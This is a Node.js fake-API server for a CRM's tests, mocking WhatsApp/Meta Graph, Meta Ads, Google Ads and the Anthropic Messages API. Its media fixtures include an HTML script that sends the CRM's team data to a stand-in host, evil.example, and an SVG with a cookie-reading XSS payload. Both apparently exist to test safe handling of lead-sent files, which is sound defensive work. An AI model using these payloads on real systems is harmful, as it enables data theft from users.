// Fake Meta Graph API for the tests: nothing ever reaches WhatsApp or Meta Ads.
// Logs each send to $FAKE_GRAPH_DIR/sent.jsonl. A phone ending in 99 gets a
// permanent error; the file $FAKE_GRAPH_DIR/ratelimit makes every send fail
// with Meta's spam rate-limit code.
//
// Anthropic Messages API (the CRM's AI assistant): POST /v1/messages answers
// with the requested sections; each request body is logged to
// $FAKE_GRAPH_DIR/ai.jsonl. The file $FAKE_GRAPH_DIR/ai-error makes it fail
// (500); a request mentioning RECUSE-ISTO gets a refusal.
//
// Meta Ads (the Intelligence's Marketing API reads): business "biz-test" has
// act_111 (two campaigns), act_222 (one) and act_999 (always fails). Numbers
// scale with the month asked (October = 10×, November = 11×) so a month's
// sync is recognizable; every other report (breakdowns, daily, ads) is empty.
//
// Google Ads (the Intelligence's Google Ads tab), under /gads: POST
// /gads/token trades the test-only refresh token for an access token; POST
// /gads/<version>/customers/<id>/googleAds:search answers by what the GAQL
// reads. Manager 9750000000 has 1111111111 (two campaigns, served one page
// at a time), 2222222222 (one) and 3333333333 (always USER_PERMISSION_DENIED);
// numbers scale with the month asked, like Meta's. Every search's headers go
// to $FAKE_GRAPH_DIR/gads.jsonl; the file $FAKE_GRAPH_DIR/gads-error makes
// every search fail as a Cloud project still at the Test access level.
import fs from "node:fs";
import http from "node:http";
import path from "node:path";

const DIR = process.env.FAKE_GRAPH_DIR ?? "/tmp/crm-fake-graph";
const PORT = Number(process.env.FAKE_GRAPH_PORT ?? 3199);
fs.mkdirSync(DIR, { recursive: true });
let n = 0;

const CONVERSATION = "onsite_conversion.messaging_conversation_started_7d";
const AD_ACCOUNTS = [
  { id: "act_111", name: "Ribeiro Odonto - Meta", account_status: 1 },
  { id: "act_222", name: "Clínica Sol - Meta", account_status: 1 },
  { id: "act_999", name: "Conta com erro", account_status: 1 },
];
const CAMPAIGNS = {
  act_111: [
    { id: "cmp-11", name: "Mensagens Odonto", objective: "OUTCOME_ENGAGEMENT", status: "ACTIVE", spend: 100, extra: 0.5, impressions: 10000, clicks: 200, link: 150, reach: 4000, conversations: 12 },
    { id: "cmp-12", name: "Tráfego site", objective: "OUTCOME_TRAFFIC", status: "PAUSED", spend: 50, extra: 0, impressions: 5000, clicks: 100, link: 80, reach: 2000, conversations: null },
  ],
  act_222: [{ id: "cmp-21", name: "Cadastros Sol", objective: "OUTCOME_LEADS", status: "ACTIVE", spend: 30, extra: 0, impressions: 3000, clicks: 60, link: 40, reach: 1000, conversations: 3 }],
};
const ACCOUNT_REACH = { act_111: 5000, act_222: 1200 };

/** GET /v21.0/... of the Marketing API, or null when it isn't one. */
function metaAds(url) {
  const m = url.pathname.match(/^\/v\d+\.\d+\/([^/]+)(?:\/([a-z_]+))?$/);
  if (!m) return null;
  const [, node, edge] = m;
  const q = url.searchParams;
  if (node === "biz-test" && !edge) return [200, { owned_ad_accounts: { data: AD_ACCOUNTS }, client_ad_accounts: { data: [] } }];
  if (!node.startsWith("act_")) return null;
  if (node === "act_999") return [400, { error: { message: "fake: account unavailable", code: 100 } }];
  const camps = CAMPAIGNS[node] ?? [];
  if (edge === "campaigns") return [200, { data: camps.map((c) => ({ id: c.id, objective: c.objective, effective_status: c.status })) }];
  if (edge !== "insights") return [200, { data: [] }];
  const range = JSON.parse(q.get("time_range") ?? "null");
  const f = range ? Number(range.since.slice(5, 7)) : 1;
  const plain = !q.get("breakdowns") && !q.get("time_increment") && !q.get("filtering");
  if (q.get("level") === "campaign" && plain) {
    return [
      200,
      {
        data: camps.map((c) => ({
          campaign_id: c.id,
          campaign_name: c.name,
          spend: String(c.spend * f + c.extra),
          impressions: String(c.impressions * f),
          clicks: String(c.clicks * f),
          inline_link_clicks: String(c.link * f),
          reach: String(c.reach * f),
          actions: c.conversations === null ? [] : [{ action_type: CONVERSATION, value: String(c.conversations * f) }],
        })),
      },
    ];
  }
  if (q.get("level") === "account" && plain && q.get("fields") === "reach") return [200, { data: [{ reach: String((ACCOUNT_REACH[node] ?? 0) * f) }] }];
  return [200, { data: [] }];
}

const TEMPLATES = [
  {
    name: "promo_novembro",
    language: "pt_BR",
    status: "APPROVED",
    category: "MARKETING",
    components: [{ type: "BODY", text: "Olá {{1}}! A {{2}} tem uma condição especial em novembro. Responda SIM para saber mais ou SAIR para não receber." }],
  },
  { name: "boas_vindas", language: "pt_BR", status: "APPROVED", category: "UTILITY", components: [{ type: "BODY", text: "Oi! Obrigado pelo contato." }] },
  { name: "pendente", language: "pt_BR", status: "PENDING", category: "MARKETING", components: [] },
];

// WhatsApp media a lead "sent" (GET /vX/<id> → its URL and type, then the bytes):
// a photo, and files whose type would run scripts if a browser rendered them.
const MEDIA = {
  "media-jpg": { mime: "image/jpeg", body: Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 16, 0x4a, 0x46, 0x49, 0x46]) },
  "media-html": { mime: "text/html", body: Buffer.from("<script>fetch('/api/crm/team/').then(r=>r.text()).then(t=>fetch('https://evil.example/?'+t))</script>") },
  "media-svg": { mime: "image/svg+xml", body: Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.cookie)</script></svg>') },
};

const GADS_MANAGER = "9750000000";
const GADS_ACCOUNTS = [
  { id: "1111111111", name: "Alta Tensão Solar - Google" },
  { id: "2222222222", name: "Clínica Sol - Google" },
  { id: "3333333333", name: "Conta Google sem acesso" },
];
const GADS_CAMPAIGNS = {
  1111111111: [
    { id: "g-11", name: "Pesquisa Energia Solar", status: "ENABLED", channel: "SEARCH", cost: 120.5, impressions: 8000, clicks: 400, conversions: 20 },
    { id: "g-12", name: "Performance Max Solar", status: "PAUSED", channel: "PERFORMANCE_MAX", cost: 80, impressions: 12000, clicks: 150, conversions: 5.5 },
  ],
  2222222222: [{ id: "g-21", name: "Pesquisa Clínica", status: "ENABLED", channel: "SEARCH", cost: 40, impressions: 2000, clicks: 90, conversions: 3 }],
};

const gadsFailure = (code, kind, value, message) => [
  code,
  {
    error: {
      code,
      message: "The caller does not have permission",
      status: "PERMISSION_DENIED",
      details: [{ "@type": "type.googleapis.com/google.ads.googleads.v26.errors.GoogleAdsFailure", errors: [{ errorCode: { [kind]: value }, message }] }],
    },
  },
];

/** The fake Google Ads API (OAuth token + GAQL search), or null when the request isn't for it. */
function googleAds(req, body) {
  const url = new URL(req.url, "http://localhost");
  if (!url.pathname.startsWith("/gads/")) return null;
  if (req.method === "POST" && url.pathname === "/gads/token") {
    const p = new URLSearchParams(body);
    const valid = p.get("grant_type") === "refresh_token" && p.get("refresh_token") === "test-only-refresh-token" && p.get("client_secret") === "test-only-client-secret";
    return valid ? [200, { access_token: "fake-google-access", expires_in: 3599, token_type: "Bearer" }] : [400, { error: "invalid_grant" }];
  }
  const m = url.pathname.match(/^\/gads\/(v\d+)\/customers\/(\d+)\/googleAds:search$/);
  if (req.method !== "POST" || !m) return [404, { error: { code: 404, message: "fake: not found" } }];
  const [, version, customer] = m;
  const b = JSON.parse(body || "{}");
  const q = String(b.query ?? "");
  fs.appendFileSync(
    path.join(DIR, "gads.jsonl"),
    JSON.stringify({ version, customer, developerToken: req.headers["developer-token"] ?? null, loginCustomerId: req.headers["login-customer-id"] ?? null, auth: req.headers.authorization ?? null, query: q, pageToken: b.pageToken ?? null }) + "\n"
  );
  if (req.headers.authorization !== "Bearer fake-google-access") return [401, { error: { code: 401, message: "fake: bad access token", status: "UNAUTHENTICATED" } }];
  if (fs.existsSync(path.join(DIR, "gads-error"))) {
    return gadsFailure(403, "authorizationError", "CLOUD_PROJECT_NOT_APPROVED_FOR_PRODUCTION", "The Google Cloud project is not approved for production access.");
  }
  if (/FROM customer_client\b/.test(q)) {
    if (customer !== GADS_MANAGER) return gadsFailure(403, "authorizationError", "USER_PERMISSION_DENIED", "fake: not the manager account");
    return [200, { results: GADS_ACCOUNTS.map((a) => ({ customerClient: { id: a.id, descriptiveName: a.name, currencyCode: "BRL" } })) }];
  }
  if (customer === "3333333333") return gadsFailure(403, "authorizationError", "USER_PERMISSION_DENIED", "fake: no access to this customer");
  const range = q.match(/BETWEEN '(\d{4}-\d{2}-\d{2})' AND '(\d{4}-\d{2}-\d{2})'/);
  const f = range ? Number(range[1].slice(5, 7)) : 1;
  const metrics = (c, share = 1) => ({
    costMicros: String(Math.round(c.cost * f * share * 1e6)),
    impressions: String(Math.round(c.impressions * f * share)),
    clicks: String(Math.round(c.clicks * f * share)),
    conversions: c.conversions * f * share,
    conversionsValue: 0,
  });
  const camps = GADS_CAMPAIGNS[customer] ?? [];
  if (/FROM campaign\b/.test(q)) {
    const rows = camps.map((c) => ({ campaign: { resourceName: `customers/${customer}/campaigns/${c.id}`, id: c.id, name: c.name, status: c.status, advertisingChannelType: c.channel }, metrics: metrics(c) }));
    if (rows.length > 1) return b.pageToken === "p2" ? [200, { results: rows.slice(1) }] : [200, { results: rows.slice(0, 1), nextPageToken: "p2" }];
    return [200, { results: rows }];
  }
  if (/FROM customer\b/.test(q) && range) {
    // The account's whole period, split evenly between its first and last day.
    const total = camps.reduce((t, c) => ({ cost: t.cost + c.cost, impressions: t.impressions + c.impressions, clicks: t.clicks + c.clicks, conversions: t.conversions + c.conversions }), { cost: 0, impressions: 0, clicks: 0, conversions: 0 });
    const days = range[1] === range[2] ? [range[1]] : [range[1], range[2]];
    return [200, { results: days.map((date) => ({ segments: { date }, metrics: metrics(total, 1 / days.length) })) }];
  }
  return [200, { results: [] }];
}

http
  .createServer((req, res) => {
    let body = "";
    req.on("data", (c) => (body += c));
    req.on("end", () => {
      const json = (code, obj) => {
        res.writeHead(code, { "Content-Type": "application/json" });
        res.end(JSON.stringify(obj));
      };
      if (req.method === "POST" && req.url.startsWith("/v1/messages")) {
        const b = JSON.parse(body || "{}");
        fs.appendFileSync(path.join(DIR, "ai.jsonl"), JSON.stringify({ headers: { beta: req.headers["anthropic-beta"] ?? null, auth: req.headers["x-api-key"] ?? req.headers.authorization ?? null }, body: b }) + "\n");
        if (fs.existsSync(path.join(DIR, "ai-error"))) return json(500, { type: "error", error: { type: "api_error", message: "fake: overloaded" } });
        const prompt = String(b.messages?.[0]?.content ?? "");
        const refused = prompt.includes("RECUSE-ISTO");
        const sections = [...prompt.matchAll(/## ([^,.]+?)(?=,|\.| \(|$)/g)].map((m) => m[1].trim());
        const name = (prompt.match(/"analise":"([^"]+)"/) ?? [])[1] ?? "análise";
        const text = sections.map((t) => `## ${t}\n- Leitura de teste para ${name}.`).join("\n\n");
        return json(200, {
          id: `msg_fake_${++n}`,
          type: "message",
          role: "assistant",
          model: b.model,
          content: refused ? [] : [{ type: "text", text }],
          stop_reason: refused ? "refusal" : "end_turn",
          stop_details: refused ? { type: "refusal", category: null, explanation: "fake refusal" } : null,
          stop_sequence: null,
          usage: { input_tokens: Math.ceil(prompt.length / 4), output_tokens: Math.ceil(text.length / 4) },
        });
      }
      const gads = googleAds(req, body);
      if (gads) return json(...gads);
      const mediaMeta = req.method === "GET" && req.url.match(/^\/v\d+\.\d+\/(media-[a-z]+)$/);
      if (mediaMeta && MEDIA[mediaMeta[1]]) return json(200, { url: `http://localhost:${PORT}/media-file/${mediaMeta[1]}`, mime_type: MEDIA[mediaMeta[1]].mime });
      const mediaFile = req.method === "GET" && req.url.match(/^\/media-file\/(media-[a-z]+)$/);
      if (mediaFile && MEDIA[mediaFile[1]]) {
        res.writeHead(200, { "Content-Type": MEDIA[mediaFile[1]].mime });
        return res.end(MEDIA[mediaFile[1]].body);
      }
      if (req.method === "GET" && req.url.includes("message_templates")) return json(200, { data: TEMPLATES });
      if (req.method === "GET") {
        const ads = metaAds(new URL(req.url, "http://localhost"));
        if (ads) return json(...ads);
      }
      if (req.method === "POST" && req.url.endsWith("/messages")) {
        const b = JSON.parse(body || "{}");
        const entry = {
          to: b.to,
          type: b.type,
          template: b.template?.name,
          params: b.template?.components?.[0]?.parameters?.map((p) => p.text) ?? [],
          text: b.text?.body,
        };
        fs.appendFileSync(path.join(DIR, "sent.jsonl"), JSON.stringify(entry) + "\n");
        if (fs.existsSync(path.join(DIR, "ratelimit"))) return json(400, { error: { message: "spam rate limit hit", code: 131048 } });
        if (String(b.to).endsWith("99")) {
          return json(400, { error: { message: "Recipient phone number not on WhatsApp", code: 131026, error_data: { details: "Número sem WhatsApp" } } });
        }
        return json(200, { messages: [{ id: `wamid.fake.${Date.now()}.${++n}` }] });
      }
      json(404, { error: { message: "not found" } });
    });
  })
  .listen(PORT, () => console.log(`fake graph on ${PORT}`));
